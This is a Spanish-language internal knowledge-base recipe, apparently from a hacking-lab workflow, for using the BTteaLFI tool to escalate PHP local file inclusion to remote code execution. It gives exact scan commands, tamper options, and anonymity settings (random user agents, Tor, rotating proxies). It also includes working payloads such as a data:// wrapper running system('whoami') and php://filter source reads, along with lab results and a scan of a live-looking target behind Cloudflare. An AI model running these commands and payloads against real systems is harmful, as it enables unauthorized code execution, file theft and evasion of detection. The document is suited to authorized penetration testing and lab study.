# KB-BTF-01 — LFI→RCE con BTteaLFI (targets PHP con sink de inclusión)
Estado: ✅ VERIFICADA | Origen: evaluación e integración BTteaLFI v3.0#beta.20 (25-dic-2026) | Última prueba: 2026-12-25

## ¿Cuándo? (señal-disparo exacta)
Target PHP con posible `include()`/`require()` de parámetros (`.php?page=`, themes, lang=, plantillas). Disparar cuando: (a) el fingerprint dice PHP y un parámetro refleja contenido de fichero; (b) LFI a medias —lee ficheros pero no hay RCE—: el escalón siguiente son log-poisoning / RFI / pearcmd / CGI, que esta herramienta prueba AUTOMÁTICAMENTE en ese orden; (c) auditoría de código fuente vía LFI (KB-SRC-01) necesita lectura sistemática de ficheros.

## Precondiciones verificables
- Python 3.x en el operador (stdlib pura, cero deps — verificado 3.12.10, 25-dic-2026).
- Herramienta instalada en `C:/Users/ADMIN/htb-lab/tools/bin/BTteaLFI/v3.0-beta.20/bttealfi.py` (fila TR-BTF-01 + `_manifest.json` completo).
- Parámetro inyectable identificado, o `-r requestfile` de Burp.
- RCE vía `data://` exige `allow_url_include=On` en el target (default Off en PHP 8 → el fallback log-poisoning beta.20 cubre ese caso; en Windows con `php -S` los logs van a stderr: apuntar `error_log` a fichero o usar RFI/CGI).

## Ejecución exacta (argv tipado)
```bash
cd "C:/Users/ADMIN/htb-lab/tools/bin/BTteaLFI/v3.0-beta.20"
# escaneo completo (12 técnicas; SUP/RC politan — ver gotchas)
python bttealfi.py -u "http://TARGET/vuln.php?page=" --batch --timeout 5
# presupuesto acotado: saltar las técnicas de polls
python bttealfi.py -u "..." --batch --timeout 5 --skip-technique SUP,RC
# payload filtrado por el target: tamper scripts (14 disponibles en tamper/)
python bttealfi.py -u "..." --batch --tamper dotslashobfuscate
# anonimato/huella (ver ops/opsec.md §Anonimato): UA random, verificación Tor, proxies round-robin
python bttealfi.py -u "..." --batch --random-agent --check-tor --proxy-file proxies.txt
```

## Parser/salida esperada
Bloque final `---Parameter: <p> (<METodo>)---` con un par `Type:`/`Payload:` por técnica detectada (absolute path, relative path - N Traversal depth, php://filter wrapper, path truncation, data:// wrapper, RFI, SSRF, …) + fingerprint (`web server operating system`, `web application technology`). Todo se guarda en `.saves/<host>/<hash>.json` (evidencia re-leíble). Exit 0 = scan completado (no implica hallazgo: leer el bloque).

## Prueba positiva (oráculo R39) — 2026-12-25
Lab LFI local (`php -S` 8.4.27, `vuln.php` con `include($_GET['page'])`, `allow_url_include=On`):
- Scan completo → **8 técnicas detectadas en 11 s, exit 0** (AP, RP-7, php://filter, truncation-256, data://, RFI, SSRF; gopher/pearcmd/CGI correctamente negativos en ese entorno).
- Diferencial manual triple: `?page=secreto.txt` → `NONCE-LFI-01 f5f928ca7d49` (lectura arbitraria) · `?page=data://text/plain,<?php system('whoami');?>` → `ADMIN` (**RCE**) · `php://filter/convert.base64-encode/resource=secreto.txt` → nonce (fuente más allá de la extensión).
- **OOB integrado sin infra**: RFI/SSRF confirmados por callback al listener propio (`lib/oob_server.py`; elige IP local si hay varias). No hace falta interactsh ni Collaborator para este vector.
- `--tamper dotslashobfuscate` → misma detección, exit 0 (tamper activo no rompe el diferencial).
- Campo real: `https://target.example.invalid/api/serve.php` → backend PHP detectado automáticamente, pasa Cloudflare con urllib pelado sin 403, termina "no injectable" (correcto: la API no tiene sink de inclusión).

## Gotchas/confusiones
- `SUP` prueba `/tmp/sess_bttealfi*`: en hosts Windows el session save-path no es `/tmp` → la técnica falla en silencio (UNVERIFIED en Windows; en lab Windows quedó negativa legítima).
- `RC` (race) y `SUP` politan con polls+timeout: **presupuestar minutos, no segundos** (con un vuln.php roto en lab se comió 7 min y 591 MB de log del servidor).
- `--php-wrap <valor-original>` mejora la detección php://filter cuando el parámetro tiene valor por defecto no vacío.
- Sin tags git en el repo: la versión-ancla es el commit `dc90c3d` (TR-BTF-01); updates con `git pull` dentro de la carpeta instalada.
- Páginas con Cloudflare Turnstile challenge JS: UNVERIFIED(pendiente) — si hiciera falta, `--random-agent`/`--proxy` están en la CLI.
- El disclaimer legal avisa en cada run (herramienta de ataque; uso con autorización = nuestra doctrina R8).

## Historial versión
v1 (2026-12-25): receta creada tras evaluación completa — vexscan CLEAN 0/100, instalación Cat-A con `_manifest.json`, scan real target.example.invalid, lab LFI con prueba positiva triple + tamper verificado.
